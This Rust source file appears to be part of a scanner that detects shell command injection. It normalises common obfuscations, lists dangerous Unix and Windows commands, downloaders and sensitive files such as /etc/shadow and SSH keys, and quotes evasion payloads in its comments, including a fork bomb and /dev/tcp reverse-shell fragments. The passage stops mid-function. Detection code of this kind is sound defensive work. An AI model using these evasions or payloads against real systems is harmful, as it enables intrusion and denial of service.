//! Shell command analysis: undoes common shell evasions, splits a value into the
//! commands a shell would run and recognises Unix command names from the OWASP CRS
//! `unix-shell.data` list (Apache-2.0, see `data/crs/README.md`).
//!
//! A command word on its own is weak evidence ("Hello; find attached"). What scores
//! high is a command word in a position a shell would execute it (after `;`, `|`, `&`,
//! a newline, a backtick or `$(`) together with shell-shaped arguments (`-x` flags,
//! paths, `$variables`, redirections).
//!
//! `cmd.exe` and PowerShell take the same separators (`&`, `|`, `&&`, `;` in PowerShell),
//! so Windows tools are recognised the same way, with Windows arguments (`/flag`,
//! `c:\path`).

use std::collections::HashSet;

use regex::Regex;

/// Commands that give an attacker a shell, the network or code execution.
const DANGEROUS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "csh", "tcsh", "ash", "fish", "busybox", "nc", "ncat",
    "netcat", "socat", "telnet", "curl", "wget", "lynx", "ftp", "tftp", "python", "perl", "ruby",
    "php", "lua", "node", "irb", "chmod", "chown", "rm", "mkfifo", "base64", "xxd", "gcc", "cc",
    "c89", "c99", "awk", "gawk", "nawk", "mawk", "nohup", "crontab", "sudo", "su", "eval", "exec",
    "dd", "nmap", "ssh", "scp", "cmd", "pwsh", "cscript", "wscript", "mshta", "certutil",
    "regsvr32", "rundll32", "wmic", "msiexec", "iex", "iwr", "irm",
];

/// The same for Windows names too long for the list above.
const DANGEROUS_WINDOWS: &[&str] = &[
    "powershell",
    "bitsadmin",
    "invoke-expression",
    "invoke-webrequest",
    "invoke-restmethod",
];

/// Windows commands and PowerShell aliases that attackers run: the system tools of
/// "living off the land" and of Active Directory, script hosts, downloaders. Only names
/// that are not English words (`type`, `start` and `copy` are left out).
const WINDOWS: &[&str] = &[
    "cmd", "pwsh", "cscript", "wscript", "mshta", "certutil", "regsvr32", "rundll32", "wmic",
    "msiexec", "regedit", "netsh", "schtasks", "tasklist", "taskkill", "ntdsutil", "vssadmin",
    "wevtutil", "bcdedit", "bcdboot", "dsquery", "dsget", "dsadd", "dsmod", "dsmove", "dsrm",
    "dsacls", "dsmgmt", "csvde", "ldifde", "nltest", "regasm", "regsvcs", "msbuild", "forfiles",
    "findstr", "icacls", "cacls", "takeown", "qwinsta", "quser", "esentutl", "makecab", "extrac32",
    "cmstp", "odbcconf", "pcalua", "reagentc", "iex", "iwr", "irm", "iwmi", "gwmi", "icm", "saps",
    "sajb",
];

/// The same for longer names: tools, and the PowerShell cmdlets attackers call.
const WINDOWS_LONG: &[&str] = &[
    "powershell",
    "bitsadmin",
    "systeminfo",
    "installutil",
    "diskshadow",
    "mavinject",
    "invoke-expression",
    "invoke-webrequest",
    "invoke-restmethod",
    "invoke-command",
    "invoke-item",
    "invoke-wmimethod",
    "invoke-cimmethod",
    "start-process",
    "start-bitstransfer",
    "start-job",
    "new-object",
    "remove-item",
    "set-content",
    "add-content",
    "get-content",
    "out-file",
    "set-executionpolicy",
    "set-mppreference",
    "add-mppreference",
    "get-wmiobject",
    "get-ciminstance",
    "new-service",
    "set-itemproperty",
    "new-itemproperty",
    "register-scheduledtask",
    "import-module",
    "expand-archive",
    "copy-item",
    "stop-process",
];

/// Commands that fetch what a URL argument names (so the URL is the shell-shaped
/// argument: `;curl http://…`, `& mshta http://…`).
const DOWNLOADERS: &[&str] = &[
    "curl",
    "wget",
    "lynx",
    "ftp",
    "tftp",
    "mshta",
    "certutil",
    "bitsadmin",
    "regsvr32",
    "msiexec",
    "iwr",
    "irm",
    "invoke-webrequest",
    "invoke-restmethod",
    "start-bitstransfer",
];

/// Extra command names not in the CRS list.
const EXTRA: &[&str] = &[
    "cd", "whoami", "uname", "ifconfig", "busybox", "column", "bridge", "mkfifo", "chmod", "chown",
    "netcat", "socat", "python", "python2", "python3", "base32", "hostname", "printenv", "crontab",
    "nohup", "xargs", "touch", "mkdir", "chgrp", "wget", "zstdcat", "gunzip",
];

/// Where a shell may start or end a command. `;`, `|`, `&` and a line break always
/// separate commands; parentheses and braces only where the shell grammar makes them
/// open or close one (see [`Shell::scan`]). Backticks are left to the regex indicators:
/// Markdown uses them for inline code.
const SEPARATORS: &[char] = &[';', '\n', '|', '&', '(', ')', '{', '}'];

/// Directories a shell runs commands from, for wildcard paths (`/u?r/b?n/i?`).
const BIN_DIRS: &[&[&str]] = &[
    &["bin"],
    &["sbin"],
    &["usr", "bin"],
    &["usr", "sbin"],
    &["usr", "local", "bin"],
    &["usr", "local", "sbin"],
];

/// Files an attacker reads, for wildcard arguments (`/e*c/pa*wd`).
const SENSITIVE_FILES: &[&str] = &[
    "/etc/passwd",
    "/etc/shadow",
    "/etc/group",
    "/etc/hosts",
    "/etc/hostname",
    "/etc/issue",
    "/etc/sudoers",
    "/proc/self/environ",
    "/proc/self/cmdline",
    "/proc/version",
    "/root/.bash_history",
    "/root/.ssh/id_rsa",
];

/// A command in a value and where it stands.
struct Found {
    c: Command,
    /// the value starts with it
    at_value_start: bool,
    /// the number of the segment it starts (between separators)
    segment: usize,
    /// the command that starts its segment, not one in backticks inside it
    main: bool,
    /// its output goes into a pipe
    piped: bool,
    /// only separators and blanks before it
    leading: bool,
    /// only separators, blanks, closing brackets or a comment after it
    last: bool,
    /// it ends a subshell or substitution
    closed: bool,
    /// it has a long flag (`--version`)
    long_flag: bool,
    /// it follows the value's start, or the one word a field holds, and a separator
    /// (`| id`, `127.0.0.1;pwd`, `127.0.0.1\nid`)
    appended: bool,
}

/// How a value starts, for a command line appended to it (see [`Found::appended`]).
#[derive(Clone, Copy, PartialEq, Eq)]
enum Start {
    /// with a separator
    Blank,
    /// with one word of the kind a field holds, then a separator
    Word,
    /// otherwise
    Other,
}

/// Command names that show the attacker something with no argument (`id`, `pwd`,
/// `uname`, `ipconfig`): what an injected command alone runs. Not one of the English
/// words on the command list (`more`, `top`, `date`, `watch`), nor a name of two letters
/// that also abbreviates a field (`ps`, `ip`, `cc`); `id` and `ls` are the exceptions
/// every probe list starts with.
const PROBES: &[&str] = &[
    "id", "ls", "pwd", "dir", "env", "uname", "whoami", "hostname", "ifconfig", "ipconfig",
    "netstat", "printenv", "lsof", "arp",
];

/// Whether the command `name` alone is a probe: one of [`PROBES`] or a Windows tool (no
/// English words on those lists).
fn probe(name: &str) -> bool {
    PROBES.contains(&name) || WINDOWS.contains(&name) || WINDOWS_LONG.contains(&name)
}

/// One word of the kind a field passed to a command holds: an address, a host or file
/// name, a number (`127.0.0.1`, `example.com`, `photo.jpg`, `42`). File-name characters
/// with a digit or a dot, no `=` (`a=1&b` is a query string).
fn field_word(w: &str) -> bool {
    w.len() <= 255
        && file_chars(w)
        && !w.contains('=')
        && w.bytes().any(|b| b.is_ascii_digit() || b == b'.')
}

/// Whether a segment has a long flag (`--version`): prose writes `--` with spaces
/// around it.
fn long_flag(segment: &str) -> bool {
    segment.split_whitespace().any(|w| {
        w.strip_prefix("--")
            .is_some_and(|f| f.bytes().next().is_some_and(|b| b.is_ascii_alphabetic()))
    })
}

/// A command word as a shell would run it.
struct Command {
    name: String,
    /// shell-shaped arguments: flags, paths, variables, redirections
    has_args: bool,
    /// no arguments at all
    bare: bool,
    /// the command was only reached through wildcards (`/u?r/b?n/i?`)
    globbed: bool,
    /// an argument names a sensitive file through wildcards (`/e*c/pa*wd`)
    glob_file: bool,
    /// reached through a command that runs another (`time sh -c id`, `nohup bash -i`)
    wrapped: bool,
    /// an unset variable stands before it (`$u wget x`), expanding to nothing
    after_empty: bool,
    /// the command that runs it, when it was reached through one (`time`, `env`)
    wrapper: Option<String>,
    /// arguments in the command's own syntax rather than a shell's: a number of seconds
    /// (`sleep 5`), a subcommand (`net view`), a Windows tool's words (`netsh firewall
    /// set opmode disable`), a Windows path (`type c:\…`)
    own_args: bool,
}

/// Commands that run the command after them (with their own flags first).
const WRAPPERS: &[&str] = &[
    "time", "watch", "nice", "nohup", "timeout", "sudo", "doas", "xargs", "stdbuf", "ionice",
    "strace", "ltrace", "exec", "command", "builtin", "busybox", "chroot", "setsid", "taskset",
    "flock", "unbuffer", "env",
];

pub(crate) struct Shell {
    commands: HashSet<String>,
    /// The same names sorted, so a wildcard resolves to the same command every time.
    sorted: Vec<String>,
    dangerous: HashSet<&'static str>,
    ifs: Regex,
    brace: Regex,
    class: Regex,
    empty_expansion: Regex,
    unset_variable: Regex,
    ansi_string: Regex,
    assignment: Regex,
    variable: Regex,
    windows_for: Regex,
    windows_if: Regex,
    windows_if_weak: Regex,
    function_definition: Regex,
}

impl Shell {
    pub(crate) fn new() -> Self {
        let mut commands: HashSet<String> = include_str!("../data/crs/unix-shell.data")
            .lines()
            .filter_map(|l| l.trim().strip_prefix("bin/"))
            .map(str::to_ascii_lowercase)
            .collect();
        commands.extend(
            include_str!("../data/crs/unix-shell-builtins.data")
                .lines()
                .map(str::trim)
                .filter(|l| !l.is_empty() && !l.starts_with('#'))
                .map(str::to_ascii_lowercase),
        );
        commands.extend(EXTRA.iter().map(|s| s.to_string()));
        // dangerous names first: `/???/??` may run `sh` as well as `id`
        let mut sorted: Vec<String> = commands.iter().cloned().collect();
        sorted.sort_by_key(|c| (!DANGEROUS.contains(&c.as_str()), c.clone()));
        // Windows names are commands too, but not in the Unix directories wildcards
        // resolve in
        commands.extend(WINDOWS.iter().chain(WINDOWS_LONG).map(|s| s.to_string()));
        Self {
            commands,
            sorted,
            dangerous: DANGEROUS.iter().chain(DANGEROUS_WINDOWS).copied().collect(),
            ifs: Regex::new(r"\$\{ifs[^}]*\}|\$ifs\b").unwrap(),
            // {cat,/etc/passwd} → cat /etc/passwd · {l,-lh}s → ls -lhs (with the word's
            // prefix and suffix, as Bash expands it)
            brace: Regex::new(r"([^\s{};|&()`]*)\{([^{}\s,]*,[^{}\s]*)\}([^\s{};|&()`]*)")
                .unwrap(),
            // pa[s]swd → passwd
            class: Regex::new(r"\[(\w)\]").unwrap(),
            // c$()at, c${u}at, c$@at, pi``ng, pi<()ng → cat, ping: empty expansions and
            // unset braced variables
            empty_expansion: Regex::new(r"\$\(\s*\)|\$\{\w*\}|\$[@*]|``|[<>]\(\s*\)").unwrap(),
            // curl$u, /etc$u/passwd → curl, /etc/passwd: an unset variable glued to a word
            unset_variable: Regex::new(r"([a-z0-9_./-])\$[a-z_][a-z0-9_]*").unwrap(),
            // $'whoami', $"whoami": ANSI-C and locale strings are strings
            ansi_string: Regex::new(r#"\$(['"])"#).unwrap(),
            // `c=cat;`, `a='/etc'&&`, `alias a=curl&`: a variable or alias set in the value
            assignment: Regex::new(
                r#"(?:^|[;&|\n(`]\s*)(alias\s+(?:[-+]\S*\s+)*)?(['"]?[^\s=;&|'"`$]+['"]?)=('[^']*'|"[^"]*"|[^\s;&|`]*)"#,
            )
            .unwrap(),
            variable: Regex::new(r"\$\{?([a-z_][a-z0-9_]*)\}?").unwrap(),
            windows_for: Regex::new(
                r#"\bfor(\s*/[dflr]\b[^%]*)?\s*%%?[^\s]+\s+in\s*\(.*\)\s*do\b"#,
            )
            .unwrap(),
            windows_if: Regex::new(
                r#"\bif(\s+/i)?(\s+not)?\s+(exist\s|errorlevel\s|defined\s|cmdextversion\s|[^&|;]*\s(equ|neq|lss|leq|gtr|geq)\s|[^&|;]*%[^%\s]*%?[^&|;]*==|\S+\s*==\s*\S+\s+(echo|goto|call|exit|set|cmd)\b)"#,
            )
            .unwrap(),
            windows_if_weak: Regex::new(r#"\bif\s+(\(|"|%)"#).unwrap(),
            // `f(){ … }`, `:(){ … }`: a shell function definition, its name and body
            function_definition: Regex::new(r"([^\s(){};|&`$=]+)\s*\(\s*\)\s*\{([^{}]{0,200})\}")
                .unwrap(),
        }
    }

    /// Undoes quote, backslash, `${IFS}`, brace-expansion, character-class, variable
    /// and empty-expansion tricks. Input is decoded and lowercased. Also returns the
    /// command names that were written obfuscated (split by quotes, carets, classes or
    /// expansions that a shell removes: `'wh'oami`, `/bi[n]/bash`, `curl$u`, `pi``ng`;
    /// or built by brace expansion, a variable or an alias set in the value), and
    /// whether a word names a sensitive file through wildcards or classes
    /// (`/etc/pa[s]swd`, `/e*c/pa*wd`).
    fn normalize(&self, v: &str) -> (String, HashSet<String>, bool) {
        // what the value holds decides which passes run (most values hold none of it)
        let (mut special, mut wildcard) = (false, false);
        for &b in v.as_bytes() {
            special |= SPECIAL[usize::from(b)];
            wildcard |= WILDCARD[usize::from(b)];
        }
        let dollar = special && v.contains('$');
        let v = if dollar {
            self.ansi_string.replace_all(v, "$1")
        } else {
            v.into()
        };
        let v = self.substitute(&v);
        // what a variable or alias put in is marked with quotes
        special |= matches!(v, std::borrow::Cow::Owned(_));
        let v = if dollar {
            self.ifs.replace_all(&v, " ")
        } else {
            v
        };
        // words as typed (parentheses kept: `pi<()ng`, `c$()at`)
        let mut obfuscated = HashSet::new();
        let mut glob_file = false;
        if special || wildcard {
            // padding repeats words: each distinct one is looked at once
            let mut seen: [&str; 8] = [""; 8];
            let mut n = 0;
            let mut seen_many: HashSet<&str> = HashSet::new();
            // only the words around a special or wildcard byte, found from that byte
            let bytes = v.as_bytes();
            let sep = |c: &u8| c.is_ascii_whitespace() || matches!(c, b';' | b'|' | b'&');
            let mut i = 0;
            while i < bytes.len() {
                let c = usize::from(bytes[i]);
                if !(SPECIAL[c] || WILDCARD[c]) {
                    i += 1;
                    continue;
                }
                let start = bytes[..i].iter().rposition(sep).map_or(0, |p| p + 1);
                let end = bytes[i..]
                    .iter()
                    .position(sep)
                    .map_or(bytes.len(), |p| i + p);
                i = end + 1;
                // separators are ASCII, so both ends are character boundaries
                let w = &v[start..end];
                let b = w.as_bytes();
                let has_special = b.iter().any(|&c| SPECIAL[usize::from(c)]);
                let path = wildcard && b.first() == Some(&b'/');
                if !(has_special || path) {
                    continue;
                }
                // the first few words in an array, more in a set (no allocation or hashing
                // for the usual one or two)
                let new = !seen[..n].contains(&w)
                    && if n < seen.len() {
                        seen[n] = w;
                        n += 1;
                        true
                    } else {
                        seen_many.insert(w)
                    };
                if !new {
                    continue;
                }
                if has_special {
                    obfuscated.extend(self.obfuscated_command(w));
                }
                glob_file |= path
                    && glob_path(w).is_some_and(|p| {
                        p.question
                            .is_none_or(|stem| !SENSITIVE_FILES.contains(&stem))
                            && SENSITIVE_FILES.iter().any(|f| p.matches(f))
                    });
            }
        }
        let s = self.strip(&v);
        // a brace expansion needs `{`, `,` and `}`
        if !(s.contains('{') && s.contains(',')) {
            return (s, obfuscated, glob_file);
        }
        let s = self.brace.replace_all(&s, |c: &regex::Captures| {
            let (prefix, suffix) = (&c[1], &c[3]);
            let words: Vec<String> = c[2]
                .split(',')
                .map(|alt| format!("{prefix}{alt}{suffix}"))
                .filter(|w| !w.is_empty())
                .collect();
            // `{,ifconfig}`, `{l,-lh}s`, `c{a,oun}t`: a word nobody spells so but to get
            // past a filter; a list (`{id,name}`, `*.{js,ts}`) has neither
            let evasive =
                !prefix.is_empty() || !suffix.is_empty() || c[2].split(',').any(str::is_empty);
            if evasive {
                if let Some(name) = words.first().and_then(|w| self.command_name(w)) {
                    obfuscated.insert(name);
                }
            }
            words.join(" ")
        });
        (s.into_owned(), obfuscated, glob_file)
    }

    /// `v` with what a shell removes before it runs a word: quotes, backslashes, `^`,
    /// empty expansions, unset variables glued to a word, and `[x]` classes.
    fn strip(&self, v: &str) -> String {
        let mut s: String = v
            .chars()
            .filter(|c| !matches!(c, '\\' | '\'' | '"' | '^'))
            .collect();
        // (one-character searches: `contains` with one `char` is a fast byte search)
        if s.contains('$') || s.contains('`') || s.contains("<(") || s.contains(">(") {
            s = self.empty_expansion.replace_all(&s, "").into_owned();
        }
        if s.contains('$') {
            s = self.unset_variable.replace_all(&s, "$1").into_owned();
        }
        if s.contains('[') {
            s = self.class.replace_all(&s, "$1").into_owned();
        }
        s
    }

    /// Variables and aliases set in the value, put where the value uses them:
    /// `a=/etc&&c=cat&&$c $a/passwd` → `… ''cat'' ''/etc''/passwd`,
    /// `alias a=curl&a x` → `… &''curl'' x`. The empty quotes around what was put in
    /// mark the words built so, as obfuscated ([`Self::obfuscated_command`]).
    fn substitute<'a>(&self, v: &'a str) -> std::borrow::Cow<'a, str> {
        // nothing to put in without an assignment and a use (`$x` or an alias)
        if !v.contains('=') || !(v.contains('$') || v.contains("alias")) {
            return v.into();
        }
        let mut vars: Vec<(String, String)> = Vec::new();
        let mut aliases: Vec<(String, String)> = Vec::new();
        for c in self.assignment.captures_iter(v).take(16) {
            let name = c[2].trim_matches(['\'', '"']).to_string();
            let value = c[3].trim_matches(['\'', '"']);
            if value.len() > 64 || name.is_empty() {
                continue;
            }
            if c.get(1).is_some() {
                aliases.push((name, value.to_string()));
            } else if name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') {
                vars.push((name, value.to_string()));
            }
        }
        if vars.is_empty() && aliases.is_empty() {
            return v.into();
        }
        let mut s = self
            .variable
            .replace_all(v, |c: &regex::Captures| {
                match vars.iter().rev().find(|(n, _)| *n == c[1]) {
                    Some((_, value)) => format!("''{value}''"),
                    None => c[0].to_string(),
                }
            })
            .into_owned();
        // an alias runs where a command starts: the value's start or after a separator
        for (name, value) in aliases.iter().take(4) {
            s = replace_command_word(&s, name, &format!("''{value}''"));
        }
        s.into()
    }

    /// The command `word` (raw, lowercased) runs when the shell removes what splits its
    /// name, if the word is split so on purpose: an empty quote pair (`py''thon`), a
    /// quoted part glued to more letters (`'wh'oami`, `c'at`; not a contraction like
    /// `i'd`), a `^` between letters (`w^hoami`), a one-letter class (`/bi[n]/bash`), an
    /// empty or unset expansion inside (`curl$u`, `c${x}at`, `pi$()ng`, `pi``ng`,
    /// `pi<()ng`).
    fn obfuscated_command(&self, word: &str) -> Option<String> {
        // the backticks of a substitution around the word are not part of it
        let w = if word.contains("``") {
            word
        } else {
            word.trim_matches('`')
        };
        let b = w.as_bytes();
        // a command name is letters, digits and `._/+-`; anything else must be something
        // the shell removes, or the word can't become one (most random text stops here)
        if b.len() > 128 || !b.iter().all(|&c| NAME_OR_REMOVED[usize::from(c)]) {
            return None;
        }
        if !b.iter().any(|&c| SPECIAL[usize::from(c)]) {
            return None;
        }
        let alnum = |i: usize| b.get(i).is_some_and(u8::is_ascii_alphanumeric);
        let between = |c: u8| (1..b.len()).any(|i| b[i] == c && alnum(i - 1) && alnum(i + 1));
        let quoted_part = || {
            let is_quote = |i: &usize| matches!(b[*i], b'\'' | b'"');
            let (Some(q), Some(last)) = ((0..b.len()).find(is_quote), (0..b.len()).rfind(is_quote))
            else {
                return false;
            };
            if q == last {
                // `c'at`, not a contraction (`i'd`, `don't`, `we're`) nor a quote that
                // opens a string (`"echo hi"` is split into `"echo` and `hi"`)
                q > 0
                    && alnum(q - 1)
                    && alnum(q + 1)
                    && !matches!(&w[q + 1..], "s" | "t" | "d" | "ll" | "re" | "ve" | "m")
            } else {
                // `'wh'oami`, `"w"get`: a quoted part with more of the name glued after it
                alnum(last + 1)
            }
        };
        let evasive = w.contains("''")
            || w.contains("\"\"")
            || w.contains("``")
            || w.contains("<()")
            || w.contains(">()")
            || between(b'^')
            || quoted_part()
            || self.class.is_match(w)
            || w.contains("$(")
            || w.contains("${")
            // an unset variable glued to the name (`curl$u`)
            || (1..b.len()).any(|i| {
                b[i] == b'$'
                    && alnum(i - 1)
                    && b.get(i + 1)
                        .is_some_and(|c| c.is_ascii_lowercase() || *c == b'_')
            });
        if !evasive {
            return None;
        }
        self.command_name(&self.strip(w))
    }

    /// A function that pipes itself into itself or runs itself in the background,
    /// defined in the value: a fork bomb (`:(){ :|:& };:`, `f(){ f & f; }`,
    /// `f(){ f() | f(); }`). Recursive code in other languages calls itself with
    /// arguments, and `||` / `&&` are logic, not a pipe or a background job.
    fn fork_bomb(&self, v: &str) -> bool {
        if !v.contains("()") {
            return false;
        }
        self.function_definition.captures_iter(v).take(8).any(|c| {
            let name = &c[1];
            let body: String = c[2].chars().filter(|c| !c.is_whitespace()).collect();
            let body = body.replace("()", "");
            let word = |c: char| c.is_alphanumeric() || c == '_';
            [
                format!("{name}|{name}"),
                format!("{name}&{name}"),
                format!("{name}&"),
            ]
            .iter()
            .any(|shape| {
                body.match_indices(shape.as_str()).any(|(i, _)| {
                    let before = body[..i].chars().next_back();
                    let after = body[i + shape.len()..].chars().next();
                    // whole names, and a background `&` that is not `&&`
                    let part_of_more = before.is_some_and(word)
                        || after.is_some_and(word)
                        || (shape.ends_with('&') && after == Some('&'));
                    !part_of_more
                })
            })
        })
    }

    /// The command name `word` runs, if it runs one of the known commands: its last path
    /// component, without a version (`python3.10`).
    fn command_name(&self, word: &str) -> Option<String> {
        let base = executable(word.rsplit('/').next().unwrap_or(word));
        if self.commands.contains(base) {
            return Some(base.to_string());
        }
        self.versioned(base).map(str::to_string)
    }

    /// The command `base` (a file name that is not one itself) runs with a version
    /// after its name (`python3.10`, `php7`, `gcc10.1`). Names of one or two letters
    /// have none: `sh9` and `w.5` are other words that start with them.
    fn versioned<'w>(&self, base: &'w str) -> Option<&'w str> {
        let name = base.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
        (name.len() >= 3 && name.len() < base.len() && self.commands.contains(name)).then_some(name)
    }

    /// Shell indicators for one decoded, lowercased value.
    pub(crate) fn scan(&self, value: &str) -> Vec<(&'static str, f64)> {
        let mut out = Vec::new();
        if self.windows_for.is_match(value) {
            out.push(("windows_for_loop", 7.0));
        }
        if self.windows_if.is_match(value) {
            out.push(("windows_if_command", 7.0));
        } else if self.windows_if_weak.is_match(value) {
            out.push(("windows_if_weak", 2.0));
        }
        if self.fork_bomb(value) {
            out.push(("shell_fork_bomb", 7.0));
        }

        // A sensitive file named through wildcards or a class (`/etc/pa[s]swd`) counts
        // with a command: a class is normalised away below, before the arguments are read.
        let (norm, obfuscated_names, mut glob_file) = self.normalize(value);
        let mut obfuscated = false;
        let mut chained = false;
        let mut at_start = false;
        let mut args = false;
        let mut dangerous = false;
        // a chained command with a shell's arguments, or its own (`;perf -v`, `;sleep 5`,
        // `;net view`), or on its own (`;ps`)
        let mut chained_shellish = false;
        // a dangerous command run through another (`time sh -c whoami`, `nohup bash -i`)
        let mut wrapped_dangerous = false;
        let mut globbed = false;
        let mut commands = 0;
        let mut shell_like = 0;
        let mut rest = norm.as_str();
        // a redirection glued to a word (`cat<<<id`) is split off it only when there is one
        let redirections = norm.contains('<') || norm.contains('>');
        let mut first = true;
        // Whether the segment starts where a shell reads a command: at the value's start,
        // after `;`, `|`, `&` or a line break, inside `$(…)`, `<(…)` or `>(…)`, and inside
        // a subshell `(…)` or a group `{ …; }` that itself starts where a command does.
        // Not after `)` or `}` (only a separator may follow them), nor inside the
        // parentheses of a call (`f(x)`, `node(id: $id)`). A brace elsewhere is part of a
        // word (`{}`, `id}`, `x { id }`): in GraphQL, JSON and code braces are of that kind.
        let mut at_command = true;
        // subshells and substitutions open, which a `)` may close
        let mut open = 0usize;
        // the commands found, segment by segment (`index`)
        let mut found: Vec<Found> = Vec::new();
        let mut index = 0usize;
        // whether all segments so far were blank (with `$` or a backtick) and their
        // separators `;`, `&`, `|`, `(` or a line break
        let mut lead = true;
        // What the value starts with, when a command line may follow it to the value's
        // end: nothing (`| id`, `& sleep 5`) or the one word a field holds (`127.0.0.1`,
        // `example.com`, `photo.jpg`), then `;`, `|`, `&` or a line break.
        let mut start = Start::Other;
        // whether every segment after the first, so far, was blank (`&&`, `;\n`)
        let mut gap = true;
        loop {
            let (raw_segment, after, next) = {
                let b = rest.as_bytes();
                let mut from = 0;
                // parentheses glued to a word (`f(x)`, `print('a')` in a quoted argument)
                let mut glued = 0usize;
                loop {
                    let Some(j) = rest[from..].find(SEPARATORS) else {
                        break (rest, None, None);
                    };
                    // (separators are ASCII)
                    let i = from + j;
                    let blank = || b[..i].iter().all(u8::is_ascii_whitespace);
                    let separates = match b[i] {
                        // a group opens with `{` as a word of its own where a command
                        // starts, and closes with `}` where the next command would start
                        b'{' => {
                            at_command
                                && blank()
                                && b.get(i + 1).is_some_and(u8::is_ascii_whitespace)
                        }
                        b'}' => at_command && blank(),
                        // a call's parentheses are part of a word: a shell would refuse
                        // them, so they come from code or from a quoted argument the
                        // normaliser took the quotes from (`python -c "print('x')"`)
                        b'(' if i > 0 && (b[i - 1].is_ascii_alphanumeric() || b[i - 1] == b'_') => {
                            glued += 1;
                            false
                        }
                        b')' if glued > 0 => {
                            glued -= 1;
                            false
                        }
                        // `2>&1`, `<&3`, `&>/tmp/x`: part of a redirection
                        b'&' if (i > 0 && matches!(b[i - 1], b'<' | b'>'))
                            || b.get(i + 1) == Some(&b'>') =>
                        {
                            false
                        }
                        _ => true,
                    };
                    if separates {
                        break (&rest[..i], Some(b[i]), Some(&rest[i + 1..]));
                    }
                    from = i + 1;
                }
            };
            // `$(` opens a command like `(`: drop the `$` left at the end of the segment
            let segment = raw_segment.strip_suffix('$').unwrap_or(raw_segment);
            // `cat $(…)`, `diff <(…) …`: a substitution in an argument
            let expansion = raw_segment.ends_with(['$', '<', '>']);
            let command = if at_command {
                self.command(segment, redirections)
            } else {
                None
            };
            // PowerShell runs a parenthesised pipeline as an argument (`iex (iwr …)`)
            let powershell = command.as_ref().is_some_and(|c| {
                WINDOWS.contains(&c.name.as_str()) || WINDOWS_LONG.contains(&c.name.as_str())
            });
            // Whether the command ends where a shell ends one: a separator, the value's
            // end, the `)` of an open subshell or substitution, or a substitution in its
            // arguments. Not a `(` (`id (x)`, `x = (`: a syntax error in a shell) nor a
            // `)` that nothing opened.
            let ends = match after {
                Some(b')') => open > 0,
                Some(b'(') => expansion || powershell,
                _ => true,
            };
            if after == Some(b')') {
                open = open.saturating_sub(1);
            }
            let next_at_command = match after {
                Some(b';' | b'\n' | b'|' | b'&' | b'{') => true,
                Some(b'(') => {
                    let opens =
                        expansion || powershell || (at_command && segment.trim().is_empty());
                    open += usize::from(opens);
                    opens
                }
                _ => false,
            };
            // A line that holds one word (`\n  id\n`) is an item of a list: the fields of a
            // GraphQL query, a word list. A command on its own counts after `;`, `|` or
            // `&` (`;id;`), or written to hide its name (`\n/b?n/wh?ami`).
            let own_line = !first
                && norm.as_bytes()[norm.len() - rest.len() - 1] == b'\n'
                && matches!(after, None | Some(b'\n'));
            if first {
                start = match segment.trim() {
                    _ if !after.is_some_and(|a| b";|&\n".contains(&a)) => Start::Other,
                    "" => Start::Blank,
                    w if field_word(w) => Start::Word,
                    _ => Start::Other,
                };
            }
            // the segment follows that start (and blank segments only)
            let appended = !first && start != Start::Other && gap;
            // A command alone on the value's last line counts after that start
            // (`127.0.0.1\nid`): a list has more than one item before it.
            let appended_line = appended && next.is_none_or(|n| n.trim().is_empty());
            let command = command.filter(|c| {
                let list_item = own_line
                    && c.bare
                    && !c.globbed
                    && !c.after_empty
                    && !obfuscated_names.contains(&c.name);
                ends && (!list_item || (appended_line && probe(&c.name)))
            });
            // Inside backticks a shell runs a command too. Markdown uses them for inline
            // code, so there only a command hidden behind wildcards counts, or one whose
            // substitution follows a separator with no space (`;`cat<<<id``): its output
            // is run as a command, and prose puts a space before a code span.
            // (or inside a parameter expansion: `${`id`}`)
            let substituted = (!first && at_command && segment.starts_with('`'))
                || segment.split('`').next().is_some_and(|s| s.ends_with("${"));
            let in_backticks = segment
                .split('`')
                .skip(1)
                .step_by(2)
                .enumerate()
                .filter_map(|(k, s)| {
                    self.command(s, redirections)
                        .filter(|c| c.globbed || (k == 0 && substituted))
                })
                .map(|c| (c, false));
            // nothing before the command but separators and blanks (`;id`, `| id`, `$(id)`)
            let leading = lead;
            lead = lead
                && raw_segment
                    .bytes()
                    .all(|b| b.is_ascii_whitespace() || b"$`".contains(&b))
                && after.is_none_or(|a| a.is_ascii_whitespace() || b";&|(".contains(&a));
            // nothing after it but separators, blanks, closing brackets or a comment
            // (only read where there is a command: random text has many segments)
            let last = (command.is_some() || segment.contains('`'))
                && next.is_none_or(|n| {
                    let n =
                        n.trim_start_matches(|c: char| c.is_whitespace() || ";&|)`}".contains(c));
                    n.is_empty() || n.starts_with('#')
                });
            // its output goes into a pipe (`|`, not `||`)
            let piped = after == Some(b'|') && !next.is_some_and(|n| n.starts_with('|'));
            // it ends a subshell or substitution (`(sh)0>/dev/tcp/…`, `x$(id)x`)
            let closed = after == Some(b')') && ends;
            if let Some(c) = command {
                found.push(Found {
                    c,
                    at_value_start: first,
                    segment: index,
                    main: true,
                    piped,
                    leading,
                    last,
                    closed,
                    long_flag: long_flag(segment),
                    appended,
                });
            }
            found.extend(in_backticks.map(|(c, _)| Found {
                c,
                at_value_start: false,
                segment: index,
                main: false,
                piped: false,
                leading,
                last,
                closed: false,
                long_flag: false,
                appended: false,
            }));
            if !first {
                gap &= segment.trim().is_empty();
            }
            index += 1;
            first = false;
            at_command = next_at_command;
            match next {
                Some(n) => rest = n,
                None => break,
            }
        }
        // Which commands a shell would run to an attacker's end. A bare command whose
        // output is piped into something that is not a command (`brand|cat|facet`,
        // `…|fetch|_load_|…`, fields of a beacon) shows nothing and does nothing; at the
        // value's end the pipe goes on into the application's own text (`a|id|`).
        // A command of one or two letters with no shell arguments inside other text
        // (`…|w|…`, `…;id x7&…` in random characters) is a command only next to another
        // one (`;id;whoami`), at the value's start (`;ps`, `| id`, `$(id)`), at its end
        // (`127.0.0.1 | id`) or as the whole of a subshell or substitution
        // (`(sh)0>/dev/tcp/…`).
        let short_plain = |f: &Found| {
            f.main
                && !f.c.has_args
                && f.c.name.len() <= 2
                && !f.c.globbed
                && !f.c.after_empty
                && !f.c.wrapped
                && !obfuscated_names.contains(&f.c.name)
        };
        let solid =
            |f: &Found| !short_plain(f) || f.at_value_start || f.leading || f.last || f.closed;
        // per segment: 1 = it starts with a command, 2 = one that counts on its own
        let mut mains = vec![0u8; index + 1];
        for f in found.iter().filter(|f| f.main) {
            mains[f.segment] = 1 | if solid(f) { 2 } else { 0 };
        }
